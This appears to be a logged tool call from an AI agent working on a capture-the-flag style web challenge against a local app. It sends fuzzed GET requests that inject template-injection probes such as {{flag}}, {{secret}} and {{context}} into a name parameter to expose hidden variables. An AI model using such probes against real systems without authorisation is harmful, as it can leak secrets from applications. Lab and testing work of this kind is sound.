# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":3000,"max-requests":15,"packet":"GET /greet/?name={{params(n)}} HTTP/1.1\r\nHost: localhost:32916\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n\r\n","timeout":10,"variables":{"n":["{{flag}}","{{FLAG}}","{{secret}}","{{context}}","{{debug}}"]}},"identifier":"probe_context_vars"}
```

